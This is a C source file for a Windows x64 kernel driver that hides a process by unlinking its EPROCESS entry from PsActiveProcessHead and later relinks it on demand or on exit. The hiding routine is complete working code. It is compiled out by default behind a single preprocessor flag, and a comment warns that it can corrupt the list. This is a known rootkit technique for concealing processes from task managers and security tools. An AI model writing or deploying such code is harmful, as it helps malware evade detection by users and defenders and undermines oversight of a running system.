// process.c — C11, Windows x64: unlink a process from PsActiveProcessHead and put it back on demand or on exit.
#include "drv.h"

// Unlinking a live EPROCESS from PsActiveProcessHead is a corruption hazard for
// every consumer of the list. Off by default; nothing in the shipped flow calls it.
#ifndef MC_ALLOW_PROCESS_UNLINK
#define MC_ALLOW_PROCESS_UNLINK 0
#endif

static MC_HIDDEN_PROCESS* McFindProcessLocked(PEPROCESS process)
{
    for (PLIST_ENTRY link = g_Mc.HiddenProcesses.Flink; link != &g_Mc.HiddenProcesses; link = link->Flink)
    {
        MC_HIDDEN_PROCESS* record = CONTAINING_RECORD(link, MC_HIDDEN_PROCESS, Link);
        if (record->Process == process)
            return record;
    }
    return NULL;
}

static PLIST_ENTRY McProcessLinks(PEPROCESS process)
{
    return (PLIST_ENTRY)((PUCHAR)process + MC_EPROCESS_ACTIVE_PROCESS_LINKS);
}

static VOID McReinsertLocked(PEPROCESS process)
{
    PLIST_ENTRY links = McProcessLinks(process);
    PLIST_ENTRY head = McProcessLinks(PsInitialSystemProcess);
    InsertHeadList(head, links);
}

NTSTATUS McHideProcess(PEPROCESS process)
{
#if !MC_ALLOW_PROCESS_UNLINK
    UNREFERENCED_PARAMETER(process);
    return STATUS_NOT_SUPPORTED;
#else
    if (!process || process == PsInitialSystemProcess)
        return STATUS_INVALID_PARAMETER;
    if (!McProcessActive(process))
        return STATUS_PROCESS_IS_TERMINATING;

    ExAcquireFastMutex(&g_Mc.Lock);
    if (McFindProcessLocked(process))
    {
        ExReleaseFastMutex(&g_Mc.Lock);
        return STATUS_ALREADY_REGISTERED;
    }
    ExReleaseFastMutex(&g_Mc.Lock);

    MC_HIDDEN_PROCESS* record = ExAllocatePool2(POOL_FLAG_NON_PAGED, sizeof(*record), MC_TAG);
    if (!record)
        return STATUS_INSUFFICIENT_RESOURCES;

    RtlZeroMemory(record, sizeof(*record));
    record->Process = process;

    ExAcquireFastMutex(&g_Mc.Lock);
    if (McFindProcessLocked(process))
    {
        ExReleaseFastMutex(&g_Mc.Lock);
        ExFreePoolWithTag(record, MC_TAG);
        return STATUS_ALREADY_REGISTERED;
    }

    PLIST_ENTRY links = McProcessLinks(process);
    record->SavedLinks = *links;
    RemoveEntryList(links);
    links->Flink = links;
    links->Blink = links;

    ObReferenceObject(process);
    InsertTailList(&g_Mc.HiddenProcesses, &record->Link);
    ExReleaseFastMutex(&g_Mc.Lock);
    return STATUS_SUCCESS;
#endif
}

NTSTATUS McShowProcess(PEPROCESS process)
{
    ExAcquireFastMutex(&g_Mc.Lock);
    MC_HIDDEN_PROCESS* record = McFindProcessLocked(process);
    if (!record)
    {
        ExReleaseFastMutex(&g_Mc.Lock);
        return STATUS_NOT_FOUND;
    }

    RemoveEntryList(&record->Link);
    if (McProcessActive(process))
        McReinsertLocked(process);
    ExReleaseFastMutex(&g_Mc.Lock);

    ObDereferenceObject(process);
    ExFreePoolWithTag(record, MC_TAG);
    return STATUS_SUCCESS;
}

VOID McShowAllProcesses(VOID)
{
    for (;;)
    {
        ExAcquireFastMutex(&g_Mc.Lock);
        if (IsListEmpty(&g_Mc.HiddenProcesses))
        {
            ExReleaseFastMutex(&g_Mc.Lock);
            break;
        }

        PLIST_ENTRY link = RemoveHeadList(&g_Mc.HiddenProcesses);
        MC_HIDDEN_PROCESS* record = CONTAINING_RECORD(link, MC_HIDDEN_PROCESS, Link);
        if (McProcessActive(record->Process))
            McReinsertLocked(record->Process);
        ExReleaseFastMutex(&g_Mc.Lock);

        ObDereferenceObject(record->Process);
        ExFreePoolWithTag(record, MC_TAG);
    }
}

VOID McForgetProcess(PEPROCESS process)
{
    ExAcquireFastMutex(&g_Mc.Lock);
    MC_HIDDEN_PROCESS* record = McFindProcessLocked(process);
    if (record)
        RemoveEntryList(&record->Link);
    ExReleaseFastMutex(&g_Mc.Lock);

    if (record)
    {
        ObDereferenceObject(process);
        ExFreePoolWithTag(record, MC_TAG);
    }
}
